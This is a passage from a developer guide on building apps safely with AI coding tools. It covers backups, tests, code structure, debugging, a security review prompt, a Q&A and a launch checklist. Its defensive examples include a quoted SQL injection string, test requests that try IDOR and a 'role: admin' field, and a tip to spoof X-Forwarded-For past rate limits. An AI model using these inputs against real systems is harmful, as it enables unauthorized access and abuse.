createdb notenest_restore_test pg_restore -d notenest_restore_test
--no-owner notenest_2026-11-07_0200.dump psql notenest_restore_test -c
"SELECT count(\*) FROM users; SELECT max(created_at) FROM notes;"

How long did it take? That is your RTO (how fast you are back). How old
was the last backup? That is your RPO (how much data you can lose).

Fix 3: guard against dangerous queries

BEGIN; DELETE FROM notes WHERE user_id = 42 AND archived; -- how many
rows? You expected "DELETE 12" and got "DELETE 120000"? → ROLLBACK;
COMMIT;

Do direct work on the production DB inside a transaction: BEGIN → check
→ COMMIT or ROLLBACK .

Consider soft delete ( deleted_at timestamptz ) on important tables, so
a user's "deleted by mistake" can be restored.

### Source PDF --- page 46

See DROP , TRUNCATE , DELETE or ALTER ... TYPE in an AI-written
migration? Stop and read it.

Fix 4: deploy rollback

Know the git tag/commit of every deploy. Platforms (Vercel, Render,
Railway) have a "Rollback to previous deploy" button. Find it before you
need it.

Keep migrations backward compatible: new code should run on the old
schema, and old code on the new schema. Then rollbacks are safe. (Need
to drop a column? Remove its usage from the code first, deploy, then
drop it in the next deploy.)

Put big features behind a feature flag: if (flags.newEditor) . If
something breaks, turn the flag off. No deploy needed.

🔍 1-minute test: three questions: (1) When was the last backup? (2)
Have you ever restored one? (3) If a deploy breaks right now, how many
minutes to bring the old version back? Any "I don't know" is today's
task.

### Source PDF --- page 47

PART 4 Code Quality

The code is yours, so the understanding must be yours too

19 Tests · 20 Structure · 21 Prompt fix = new bugs · 22 Debugging your
own code

### Source PDF --- page 48

19 · CODE No tests at all

What happens

After every prompt, you open the app and check by hand: does login work?
Can I create a note? After 10 features this takes 15 minutes, so you
start skipping it. Then the AI makes "a small fix" and signup breaks.
You find out 3 days later, when users complain.

Tests = a robot that checks everything in 10 seconds after every change.
In vibe coding they matter even more, because you don't read every line.

What to test? (you don't need 100% coverage)

Only the flows that cost you money, data or users when they break:

1.  Signup + login + logout

2.  Auth: 401 without login, 403 with the wrong role

3.  IDOR: user B can't view, edit or delete user A's note

4.  The happy path of the main feature (create note → list → update →
    delete)

5.  The payment flow (if you have one)

Setup: Vitest + Supertest

cd server && npm install -D vitest supertest

Keep the app separate from listen , so tests can run without a port:

// src/app.js: export const app = express(); ... (routes) ← no listen
here // src/server.js: import { app } from "./app.js";
app.listen(config.PORT);

✅ server/tests/notes.test.js

import { describe, it, expect, beforeAll } from "vitest"; import request
from "supertest"; import { app } from "../src/app.js";

async function signupAndLogin(email) { const agent = request.agent(app);
// remembers cookies await agent.post("/api/auth/signup").send({ email,
password: "password123" }).expect(201); await
agent.post("/api/auth/login").send({ email, password: "password123"
}).expect(200); return agent; }

describe("notes API", () =\> { let alice, bob, aliceNoteId;

     beforeAll(async () => {
       alice = await signupAndLogin(`alice${Date.now()}@test.com`);
       bob = await signupAndLogin(`bob${Date.now()}@test.com`);
       const res = await alice.post("/api/notes").send({ title: "Secret plan" }).expect(201);
       aliceNoteId = res.body.id;
     });

     it("returns 401 without login", async () => {

### Source PDF --- page 49

await request(app).get("/api/notes").expect(401); });

     it("lets alice read her own note", async () => {
       const res = await alice.get(`/api/notes/${aliceNoteId}`).expect(200);
       expect(res.body.title).toBe("Secret plan");
     });

     it("does NOT let bob read, edit or delete alice's note (IDOR)", async () => {
       await bob.get(`/api/notes/${aliceNoteId}`).expect(404);
       await bob.put(`/api/notes/${aliceNoteId}`).send({ title: "hacked" }).expect(404);
       await bob.delete(`/api/notes/${aliceNoteId}`).expect(404);
     });

     it("returns 400 for bad input", async () => {
       await alice.post("/api/notes").send({ title: "", role: "admin" }).expect(400);
     });

});

Run tests against a separate test database ( DATABASE_URL in the test
env). Never against production.

Tip from running these tests: the rate limiters from point 10 work in
tests too. Once you have more than 5 signups in a test run,
signupLimiter returns 429 and tests fail for the "wrong" reason. Give
each test user its own IP with agent.set("X-Forwarded-For", "10.0.0." +
n) (works because of trust proxy ), or create the limiters with a higher
limit when NODE_ENV === "test" . Keep at least one test that checks the
429.

React: one or two important component tests

cd client && npm install -D vitest @testing-library/react
@testing-library/user-event jsdom

// client/src/components/LoginForm.test.jsx import { render, screen }
from "@testing-library/react"; import userEvent from
"@testing-library/user-event"; import { LoginForm } from "./LoginForm";

it("shows an error for an invalid email", async () =\> {
render(\<LoginForm onSubmit={() =\> {}} /\>); await
userEvent.type(screen.getByLabelText(/email/i), "not-an-email"); await
userEvent.click(screen.getByRole("button", { name: /login/i }));
expect(await screen.findByText(/valid email/i)).toBeInTheDocument(); });

For bigger flows, write a Playwright end-to-end test: it opens a real
browser and does signup → note → logout. One or two of these give a lot
of confidence.

CI: tests run on every push

✅ .github/workflows/test.yml

name: test on: \[push, pull_request\] jobs: server: runs-on:
ubuntu-latest services: postgres: image: postgres:16

### Source PDF --- page 50

env: { POSTGRES_PASSWORD: postgres, POSTGRES_DB: notenest_test } ports:
\["5432:5432"\] options: --health-cmd pg_isready --health-interval 5s
--health-retries 10 env: DATABASE_URL:
postgres://postgres:postgres@localhost:5432/notenest_test JWT_SECRET:
test-secret-test-secret-test-secret-123 OPENAI_API_KEY: test defaults: {
run: { working-directory: server } } steps: - uses:
actions/checkout@v4 - uses: actions/setup-node@v4 with: { node-version:
22, cache: npm, cache-dependency-path: server/package-lock.json } - run:
npm ci - run: npm run migrate - run: npx vitest run - run: npm audit
--omit=dev --audit-level=high

Add branch protection on GitHub: failing tests = no merge. Now every AI
change has to pass the robot first.

Let AI write tests (the right way)

AI is good at writing tests, but for its own code it tends to write
tests that always pass. Use a prompt like this:

"Write Vitest + Supertest tests for this route. Besides the happy path,
always test: 401 without auth, 404 for another user's resource, 400 for
invalid input, and missing fields. Don't adjust the tests to match the
implementation. If a test fails, tell me. Don't change the code."

🔍 1-minute test: run npm test . If the command doesn't exist, add the
IDOR test file above today. That one test alone catches a lot of bugs.

### Source PDF --- page 51

20 · CODE Copy-paste, no structure

What happens

With every prompt, the AI adds new code to server.js . Three months
later: a 2,500-line file, the same validation logic in 6 places, 4
versions of formatDate . You fix a bug in one place, and the same bug
lives on in 5 other places nobody remembers.

It's hard for the AI too: a big file doesn't fit in its context, so it
writes new code without seeing the old code, and duplication grows.

Fix: split into layers

    request ─► routes/      the HTTP part: URL, status codes, req/res
                 │           (validation middleware goes here)
                 ▼
               services/    business logic: "create a note, check the limit"
                 │           (no req/res → easy to test)
                 ▼
               db/repos     SQL queries: only reading and writing data

✅ server/src/ (by feature)

src/ ├── app.js \# express setup, middleware, mounting routes ├──
server.js \# listen ├── config.js \# env validation (point 09) ├── lib/
\# logger, cache, errors, db pool ├── middleware/ \# auth, rateLimit,
validate, errorHandler └── modules/ ├── auth/ │ ├── auth.routes.js │ ├──
auth.service.js │ └── auth.schema.js ├── notes/ │ ├── notes.routes.js │
├── notes.service.js │ ├── notes.repo.js │ └── notes.schema.js └── ai/
├── ai.routes.js └── ai.service.js

// modules/notes/notes.routes.js: thin router.post("/",
validate(NoteInput), ah(async (req, res) =\> { const note = await
notesService.create(req.user.id, req.body); res.status(201).json(note);
}));

// modules/notes/notes.service.js: logic export async function
create(userId, input) { const count = await
notesRepo.countByUser(userId); if (count \>= 1000) throw new
AppError(403, "Note limit reached", "LIMIT"); return
notesRepo.insert(userId, input); }

// modules/notes/notes.repo.js: only SQL export async function
insert(userId, { title, content }) {

### Source PDF --- page 52

const { rows } = await pool.query(
`INSERT INTO notes (user_id, title, content) VALUES ($1, $2, $3)         RETURNING id, title, content, created_at`,
\[userId, title, content\]); return rows\[0\]; }

React side

client/src/ ├── api/ \# api() wrapper + notes.js, auth.js (all fetch
calls in one place) ├── features/ │ ├── auth/ \# LoginForm, useAuth,
ProtectedRoute │ └── notes/ \# NotesList, NoteEditor, useNotes (React
Query hooks) ├── components/ \# Button, Modal, Spinner (reusable, no
business logic) └── lib/ \# formatDate, cn, constants

Rules

One job = one place: fetch calls only in api/ , date formatting only in
lib/ . Tell the AI "use the existing lib/formatDate".

A file over 300 lines = time to split it.

Keep shared rules (validation, constants) in one file used by both
client and server (a shared/ folder in a monorepo).

Add ESLint + Prettier: no more style debates, and small bugs (unused
variables, a missing await) get caught.

🔍 1-minute test: which file is the biggest? ( find src -name "\*.js" \|
xargs wc -l \| sort -n \| tail ) 500+ lines = refactor. Search for a
function name like formatDate : in how many places is it defined?

### Source PDF --- page 53

21 · CODE Prompt fix = new bugs

What happens

A bug shows up. You tell the AI "fix this". The AI changes 6 files. The
bug is gone, but now the notes sort backwards and logout doesn't work.
You say "fix these too". The AI changes 4 more files... An hour later
the app is more broken than before and you don't know what changed, or
when.

This "fix loop" is the most common problem in vibe coding.

Fix: 1 prompt = 1 change = 1 commit

      git commit (all good)  ──►  1 small prompt  ──►  read the diff  ──►  run tests
             ▲                                                              │
             │                     pass? commit ◄───────────────────────────┤
             │                     fail? git restore . (go back) ◄──────────┘
             └──────────────────── next small prompt

git add -A && git commit -m "notes list working" \# save point \# ... AI
change ... git diff \# WHAT changed? read it npm test \# did anything
break? git commit -am "add tag filter" \# all good? save it \# or git
restore . && git clean -fd \# broken? back to the save point

Git is your undo button. A commit after every working state = you can
always go back. Vibe coding without commits is like playing a game
without saving.

Good prompts

❌ A bad prompt

"notes page is not working fix it"

✅ A good prompt

Bug: on /notes, the list doesn't update after creating a note. I have to
refresh. Expected: the new note appears at the top right after creating
it. Files: client/src/features/notes/NoteEditor.jsx, useNotes.js
Constraint: change only these files, don't touch server code. We use
React Query: fix it with invalidateQueries. First explain why the bug
happens, then give the minimum change.

Diff review checklist (2 minutes)

How many files changed? 8 files for a small bug = stop and ask why.

Was anything deleted? Validation, auth middleware or error handling
removed? (The AI sometimes removes a check "to fix an error"!)

A new package? Look at the package.json diff (point 12).

### Source PDF --- page 54

Hardcoded secrets or URLs? localhost , keys, passwords.

Were tests changed? Did the AI "fix" a test so it passes? That's a red
flag.

When the AI gets stuck in a loop

3 tries and the bug is still there? Stop.

1.  git restore . : go back to the last working state.

2.  Open a new chat (the old context is confused).

3.  Give the exact error message + steps + the relevant file.

4.  Ask the AI for a diagnosis first, not code: "Why is this error
    happening? Give 3 possible reasons."

5.  Add a console.log or a breakpoint yourself (point 22) and see what
    is really happening.

🔍 1-minute test: run git log --oneline \| head -20 . Are the commits
small and meaningful, or "update", "fix", "fix2", "final final"? When
was your last commit today? More than 2 hours of uncommitted work =
commit now.

### Source PDF --- page 55

22 · CODE Can't debug your own code

What happens

An error hits production. The AI isn't available (or it keeps guessing
wrong). You open the code and... you don't understand how it works,
because you never read it. This is the biggest risk: the app is yours,
but the AI is in control.

Fix 1: get the understanding along with the code

After every big change, use this prompt:

"Explain the flow of the code you just wrote, step by step: where the
request comes from, which files it passes through, what happens in the
database, and what response goes back. What can fail? Use simple
English, in 10 lines."

Rule: you should be able to explain every file's job in one line. Can't?
Read it now.

Fix 2: learn to read error messages

TypeError: Cannot read properties of undefined (reading 'map') at
NotesList (NotesList.jsx:14:23) ← LOOK HERE: file, line 14 at
renderWithHooks (react-dom.development.js:...) ← library code, ignore

The first line: what happened ( .map ran on undefined → the data hasn't
arrived yet, or the API didn't return an array).

The first line in the stack that is YOUR file: go there.

Paste the error message exactly into Google or the AI, not in your own
words.

Fix 3: tools that are faster than AI

Tool When to use it

Browser Network tab Did the API call go out? What status? What came
back?

Browser Console Frontend errors, console.log

React DevTools What a component's props and state are right now

node --inspect + Chrome DevTools Breakpoints in server code, step by
step

VS Code debugger The same, inside the editor (F5)

pino logs + reqId What happened in production (point 17)

psql / a DB client What the data really looks like

node --inspect src/server.js \# In Chrome open chrome://inspect → "Open
dedicated DevTools for Node" → open a file → click a line for a
breakpoint

### Source PDF --- page 56

Fix 4: a debugging order (binary search)

     React UI ──► fetch request ──► Express route ──► service ──► SQL ──► DB data
        ?              ?                  ?              ?          ?        ?

Check in the middle: did the request go out correctly in the Network
tab? Yes → the problem is on the server side. No → the frontend. On the
server: did it reach the route? (log). Is the SQL correct? (log the
query + params). Is the data in the DB? (psql). Each step rules out half
of the possibilities.

Fix 5: learn a few basics

Learn these 5 things alongside vibe coding, and debugging gets 10x
easier:

1.  HTTP: methods, status codes (200, 400, 401, 403, 404, 500), headers,
    cookies

2.  JavaScript async: Promise, await , try/catch

3.  React: state, props, when useEffect runs

4.  SQL basics: SELECT, JOIN, WHERE, INDEX

5.  Git: commit, diff, restore, branch

🔍 1-minute test: pick any API route in your app and, without AI,
explain: (1) which file it lives in, (2) which middleware runs, (3)
which SQL query runs, (4) what the response is on error. Couldn't do it?
Read that file today.

### Source PDF --- page 57

PART 5 Safe Vibe Coding

AI speed + an engineer's judgement

23 Workflow · Project rules file · Security review prompt · Deploy
checklist

### Source PDF --- page 58

23 · WORKFLOW The safe vibe coding workflow

You don't have to stop vibe coding. Just run every feature through this
5-step loop:

1 · Plan 2 · Prompt 3 · Review 4 · Test 5 · Ship 5 min: what the Small,
specific, Read the git diff, npm test + the 1- Commit → CI green feature
does, which with the rules file use the checklist minute security →
deploy → monitor tables/routes, who (below) (point 21) tests can access
it

Step 1: plan (before the AI)

Write a short note. Give it to the AI too:

Feature: note sharing: a user can share a note with another email
(read-only). Data: note_shares(note_id, shared_with_user_id,
created_at), UNIQUE(note_id, shared_with_user_id) Routes: POST
/api/notes/:id/share (owner only), GET /api/shared (notes shared with
me) Access rules: owner = edit/delete/share. Shared user = read only.
Everyone else = 404. Limits: max 20 shares per note. Rate limit 30/hour.
Edge cases: sharing with yourself, an email that doesn't exist, already
shared.

The access rules line matters most. With it, IDOR (11) and auth (04)
bugs don't get written in the first place.

Step 2: a project rules file

Cursor ( .cursor/rules ), Claude Code ( CLAUDE.md ) and Copilot (
.github/copilot-instructions.md ) all read a "rules file" that goes
along with every prompt. Write it once, benefit every time:

✅ CLAUDE.md / .cursor/rules/project.md

\# Project rules: NoteNest (React + Express + Postgres)

\## Security (never break) - No secrets in client code. Third-party APIs
only via server routes. - Every route is protected by requireAuth unless
listed in PUBLIC_ROUTES. - Every query on user data filters by user_id
(ownership). Return 404, not 403. - SQL only with parameters (\$1, \$2).
Never build SQL with template strings from input. - Validate every
request body/params with zod schemas in modules/\*/x.schema.js. - Never
use dangerouslySetInnerHTML without DOMPurify. - Never log passwords,
tokens, cookies or full request bodies.

\## Code - Structure:
modules/`<feature>`{=html}/{routes,service,repo,schema}.js - Errors:
throw AppError; never send err.message/stack of unknown errors to
client. - Reuse existing helpers in lib/ before writing new ones. - New
npm package? Ask first and explain why. - Schema changes only via
migrations in src/db/migrations (with down).

\## Workflow - Make the smallest change that solves the task. Touch only
the files mentioned. - After changes: list files changed and why, and
any risks. - Write/update tests for auth, ownership and validation on
every new route.

### Source PDF --- page 59

Step 3: have the AI do a security review

Feature done? Before committing, run this prompt in a new chat (fresh
context):

"You are a senior security engineer. Review the diff below. For each
issue, give the severity (critical/high/medium/low), file:line, an
example attack and the fix. Specifically check: 1. Is auth missing on
any route? 2. Ownership checks (IDOR)? 3. SQL injection / string-built
queries? 4. XSS (dangerouslySetInnerHTML, unsafe links)? 5. Secrets or
keys in the client or logs? 6. Missing input validation? 7. Rate limits
needed (login, OTP, AI, email)? 8. Internal details leaking in errors?
9. N+1 queries or queries without LIMIT? 10. New packages: are they
genuine? Only report real issues, no generic advice. If you find
nothing, write 'No issues'."

Paste the output of git diff main...HEAD .

This is not a 100% guarantee. AI misses things too. But in 2 minutes it
catches a lot of the obvious bugs. Run the 1-minute tests (at the end of
each point) yourself as well.

Steps 4 + 5: before deploying

Check Command / where

Tests pass npm test + CI green

No vulnerable dependencies npm audit --omit=dev

No secrets in the repo gitleaks detect (install: point 09)

Env vars set (prod) Platform dashboard: DB, JWT, API keys, CORS_ORIGINS

Migrations ready Run npm run migrate on staging first

Fresh backup A manual snapshot before deploying (for big changes)

Rollback plan Which deploy came before? Where is the button?

Monitoring on Sentry + uptime check

The 15 minutes after a deploy

New errors in Sentry?

More 5xx in the logs? Walk through the main flow yourself: signup →
login → note → AI summary.

    All good? Tag it: git tag v1.4.0 && git push --tags .

When to use AI, and when not to

Give it to the AI ✅ Check yourself / think it through ⚠️

UI components, styling Auth, permissions, payment logic

CRUD boilerplate DB migrations that delete or change data

First drafts of tests Secrets, CORS, security config

### Source PDF --- page 60

Give it to the AI ✅ Check yourself / think it through ⚠️

Regex, SQL query drafts (then EXPLAIN) Direct queries on the production
DB

Explaining error messages "Fixes" that remove validation or checks

Docs, README, comments Choosing new packages

Mindset: the AI is your junior developer: very fast and very
hard-working, but sometimes confidently wrong. You are the senior. A
junior's code never goes to production without review.

### Source PDF --- page 61

24 · Q&A 25 common questions

These questions come up again and again in interviews, client calls and
team discussions. Think of your own answer first, then read.

Q1. Why is an API key in the frontend wrong, if it's in .env ? Public
env variables in Vite/Next are copied into the JS bundle at build time.
Whatever the browser gets, the user gets too. Secrets always stay on the
server, and the frontend only calls your own backend.

Q2. What is the difference between authentication and authorization?
Authentication = "who are you?" (login, 401). Authorization = "are you
allowed to do this?" (role/ownership, 403/404). IDOR is an authorization
bug: the user is logged in but accesses someone else's data.

Q3. Should a JWT go in localStorage or in a cookie? An httpOnly +
Secure + SameSite cookie is better: JavaScript can't read it, so XSS
can't steal the token. With cookies, watch out for CSRF
(SameSite=Lax/Strict, or a CSRF token for cross-site setups).

Q4. How does a parameterized query stop SQL injection? The query
structure and the values reach the database separately. The database
always treats the values as data, never as SQL code. So ' OR 1=1 -- just
stays a strange string.

Q5. Can React have XSS? Doesn't React escape everything? Yes, it can.
Through dangerouslySetInnerHTML , href="javascript:..." , rendering
third-party HTML, and things like eval . Default {text} rendering is
safe. If you must render HTML, use DOMPurify + CSP.

Q6. Why bcrypt for passwords and not SHA-256? SHA-256 is fast: a GPU can
try billions of guesses per second. bcrypt/argon2 are slow on purpose
and salted, so brute force becomes practically impossible. Fast hashes
are only fine for random tokens.

Q7. Does CORS make my API secure? No. CORS is a browser rule that stops
other websites from reading responses through your users' browsers. curl
and Postman ignore CORS. API security = auth + authorization + rate
limits + validation.

Q8. I pushed .env to GitHub by mistake. What now? First revoke/rotate
every key. Deleting the file is not enough, because the git history and
bots already have a copy. Then check billing, set alerts, and clean the
history (git filter-repo). Going forward: push protection + gitleaks.

Q9. Where is rate limiting needed? Login, signup, OTP/password reset,
AI/LLM endpoints, routes that send email/SMS, and heavy search. With
multiple instances, use a shared store (Redis). Behind a proxy, set
trust proxy correctly.

Q10. What is IDOR and how do you prevent it? Changing an object ID in
the URL/body to access someone else's data. Add an ownership condition
to every query ( AND user_id = \$2 ), return 404 when not found, and
write tests that check cross-access with two users. UUIDs help but are
not a fix.

### Source PDF --- page 62

Q11. What is slopsquatting? The AI sometimes suggests a package that
doesn't exist; attackers register that name and put malware in it.
Before installing, check downloads, the author and the repo on npm. Use
a lockfile + npm ci + Dependabot.

Q12. I already validate input on the client. Why validate on the server?
Client validation is for UX, and anyone can bypass it (curl). Server
validation is for security. Using the same zod schema in both places is
best.

Q13. What is the N+1 problem and how do you catch it? 1 query for the
list + 1 query per item = N+1. You don't see it with small data, but
with big data the app gets slow. Log the query count per request; fix it
with JOIN + aggregate, or batch with WHERE id = ANY(\$1) .

Q14. When should you add an index, and when not? On columns used often
in WHERE, JOIN and ORDER BY, and when EXPLAIN shows a Seq Scan on a big
table. Not on every column, because indexes slow down writes and use
space. Postgres doesn't index foreign keys automatically.

Q15. Why is OFFSET pagination slow? With OFFSET 50000 , the DB reads
50,000 rows and throws them away. Keyset pagination ( WHERE (updated_at,
id) \< (\$1, \$2) ) jumps straight to the right place through the index,
no matter which page.

Q16. How do you invalidate a cache? Two basic ways: TTL (when slightly
stale data is fine) and delete on write (when you need fresh data).
Always put the user ID in the key for user-specific data, or one user's
data can show up for another.

Q17. What should the app do if Redis goes down? The cache should be an
optional layer: on a Redis error, serve from the DB and don't crash
(try/catch around the cache). For the rate limiter, decide between
fail-open (allow) and fail-closed (block). For login, fail-closed is
usually safer.

Q18. Why not send the error stack trace to the client? A stack trace
contains file paths, library versions, SQL and sometimes data: a map for
attackers. Send the client a generic message + a request ID; keep the
details in logs/Sentry.

Q19. Why does an error in an async route crash Express 4? Express 4
doesn't pass rejected promises to next(err) by itself. Use try/catch +
next(err) or an asyncHandler wrapper. Express 5 handles this on its own.

Q20. What should be in logs, and what shouldn't? Should be: time, level,
request ID, user ID, route, status, latency, error stack. Shouldn't be:
passwords, tokens, cookies, API keys, full request bodies, sensitive
personal data. Use structured JSON logs (pino) so you can search them.

Q21. What are RPO and RTO? RPO = how much data you can lose (how old the
last backup is). RTO = how long until you're back up. The real test of a
backup is a restore: restore once a month and measure both.

Q22. What is a backward-compatible migration? A schema change where both
the new and the old code versions can run. Don't drop or rename a column
in one deploy: first remove its usage from the code, deploy, then drop
it. That keeps rollbacks safe.

### Source PDF --- page 63

Q23. Which tests should come first in a vibe-coded app? Auth (401/403)
and ownership (IDOR: user B can't see user A's data). These catch the
most expensive bugs and take 20-30 lines. Then the main happy path and
validation.

Q24. How do you avoid the AI "fix loop"? 1 prompt = 1 change = 1 commit.
After every change, read the git diff and run the tests. After 3 failed
tries: git restore, open a new chat, and ask for a diagnosis with the
exact error + files.

Q25. Can you build a production app with vibe coding? Yes, if you treat
the AI like a junior developer: a clear rules file, small prompts,
review every diff, tests, and your own understanding of security and
backend basics. The AI gives you speed; the judgement has to be yours.

### Source PDF --- page 64

25 · RECAP Everything on one page

\# Mistake One-line fix

03 API keys in frontend Secrets only on the server; frontend → your own
API route

04 No auth / roles requireAuth + requireRole on every route; httpOnly
cookie

05 SQL injection \$1, \$2 parameters; an allowlist for ORDER BY

06 XSS DOMPurify + safe links + CSP

07 Plain passwords bcrypt(12) / argon2; hashed reset tokens with expiry

08 CORS \* Exact origin allowlist; same-origin is best

09 .env leak .gitignore + rotate + push protection + gitleaks

10 No rate limit Login/AI/OTP limits; Redis store; trust proxy

11 IDOR AND user_id = \$2 in every query; 404; tests

12 Bad packages Verify before install; audit; Dependabot; npm ci

12+ No validation zod schemas + helmet headers + HTTPS

13 No schema NOT NULL, UNIQUE, FK, CHECK + migrations

14 N+1 / no index JOIN/batch; index on WHERE/ORDER BY; EXPLAIN

15 No cache Cache-aside + TTL; user ID in the key

16 No error handling Global handler; AppError; timeouts; error boundary

17 No logs pino + redact; Sentry; /health + uptime

18 No backups PITR/pg_dump; monthly restore test; rollback plan

19 No tests Auth + IDOR + happy path; CI

20 No structure routes → service → repo; feature folders

21 Fix loop 1 prompt = 1 change = 1 commit; read the diff

22 Can't debug Read stack traces; Network tab; breakpoints; basics

In one line: AI can write the code. Security, data and system design are
things you have to learn yourself. That is what turns an "AI user" into
an "engineer".

### Source PDF --- page 65

CHECKLIST · PRINT IT Pre-launch checklist

Tick these before every launch or big feature. Even one empty 🔐 box =
don't launch.

🔐 SECURITY

☐ No secrets in the client bundle (DevTools search: sk-, key, secret)

☐ requireAuth on every non-public route; requireRole on admin routes

☐ Token in an httpOnly + Secure + SameSite cookie

☐ All SQL parameterized; dynamic sort/columns from an allowlist

☐ dangerouslySetInnerHTML only with DOMPurify; links validated

☐ Passwords use bcrypt/argon2; reset tokens hashed with expiry

☐ CORS has exact origins; no \* with credentials

☐ .env gitignored; history clean; push protection ON; leaked keys
rotated

☐ Rate limits on login, signup, OTP/reset, AI, email

☐ Ownership check in every query; two-user IDOR test passes

☐ npm audit clean (high/critical); new packages verified

☐ zod validation on every route; helmet; HTTPS; body size limit

⚙️ BACKEND

☐ Schema: NOT NULL, UNIQUE, FK, CHECK; migrations with down

☐ No N+1 on main pages; LIMIT/pagination on every list

☐ EXPLAIN on slow queries; the needed indexes exist

☐ Heavy reads cached (user ID in key); the app works if Redis is down

☐ Global error handler; no stack traces to the client; timeouts set

☐ Structured logs (redacted); Sentry; /health + uptime alert

☐ Automated backups ON; restore tested this month; rollback plan ready

🧠 CODE

☐ Tests: auth, IDOR, validation, main flow; CI green

☐ Feature folders; no 500+ line files; helpers reused

☐ Read the diff of every AI change; small commits

☐ I can explain the main flows' code without AI

Found these notes useful? Save them and send them to a friend who is
building apps with vibe coding 🚀

                  Follow @design_with_vinod · 1 topic every day 💪

------------------------------------------------------------------------

## Reusable OpenCode prompt

Copy this prompt when asking OpenCode to implement or review a feature:

``` text
Read `vive-checklist.md` completely enough to apply the relevant rules to this task.
First inspect the existing repository and identify its actual architecture and conventions.
This project uses Laravel + Vue + Inertia; do not introduce React, Express or a second backend.

Task: [DESCRIBE THE FEATURE OR BUG]

Before editing:
1. Identify affected files, routes, models, policies, validation, database schema and tests.
2. Explain the implementation plan and security/performance risks.
3. Identify edge cases and authorization/ownership requirements.

Implementation requirements:
- Follow existing project patterns and keep changes small.
- Enforce all security and business rules server-side.
- Validate all input server-side.
- Prevent IDOR, mass assignment, injection, XSS and information leaks.
- Protect secrets and rate-limit sensitive/expensive operations.
- Consider N+1 queries, indexes, pagination, caching and large datasets.
- Handle loading, empty, validation, failure and retry states in the UI.
- Add or update automated tests, including negative/unauthorized cases.
- Do not make destructive schema/data changes without explaining the risk and getting approval.

After editing:
1. Review the complete git diff.
2. Run relevant tests, linting, formatting and static analysis.
3. Report exact commands and results.
4. List changed files, security checks, performance considerations and remaining risks.
5. Do not claim success for anything not actually tested.
```
